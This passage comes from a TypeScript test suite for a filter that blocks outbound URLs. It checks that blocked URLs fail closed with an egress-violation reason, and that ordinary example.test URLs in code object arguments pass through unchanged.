      assert.equal(report.sanitizedReport, prefix + "__BB_EGRESS_BLOCKED_URL_001__" + suffix);
      for (const file of ["src/theme.ts", "README.md"]) {
        const patch = filterCase({ trust, patchDiff: createDiff(file, text.split("\n")) });
        assert.equal(patch.ok, false, `${trust} ${file}: ${text}`);
        assertFailClosed(patch, "egress-violation");
        assert.equal(patch.events.at(-1)?.reason, reason);
      }
    }
  }
});

test("Б6 keeps ordinary HTTP URLs in object arguments to source code calls", () => {
  const lines = [
    'const config = { ref:"https://api.example.test/theme" };',
    'register({ url:"https://api.example.test/theme", enabled: true });',
    'register({ enabled: true, url:"https://api.example.test/theme" });',
    'register({ label: "}", url:"https://api.example.test/theme" });',
    "register({ label: '}', url:\"https://api.example.test/theme\" });",
    'register({ label: `}`, url:"https://api.example.test/theme" });',
    'register({ enabled: true, /* } */ url:"https://api.example.test/theme" });',
    'register({ enabled: true, // }\nurl:"https://api.example.test/theme" });',
    String.raw`register({ pattern: /\(/, url:"https://api.example.test/theme" });`,
    'register({ pattern: /[({]/, url:"https://api.example.test/theme" });',
    String.raw`register({ pattern: /\}/g, url:"https://api.example.test/theme" });`,
    String.raw`register({ pattern: () => /\(/, url:"https://api.example.test/theme" });`,
    'register({ ratio: a / b, url:"https://api.example.test/theme" });',
    'register({ ratio: (a / b) / c, url:"https://api.example.test/theme" });',
    'register({ ratio: (a! / b) / c, url:"https://api.example.test/theme" });',
    'register({ ratio: (fn()! / b) / c, url:"https://api.example.test/theme" });',
    String.raw`register({ ratio: a / /\(/.source.length, url:"https://api.example.test/theme" });`,
    String.raw`register({ ok: !/\(/.test(x), url:"https://api.example.test/theme" });`,
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const line of lines) {
      const patchDiff = createDiff("src/theme.ts", line.split("\n"));
      const result = filterCase({ trust, patchDiff });
      assert.ok(result.ok, result.ok ? "" : result.message + ": " + line);
      assert.equal(result.sanitizedPatch, patchDiff);
      assert.deepEqual(result.events, []);
    }
  }
});
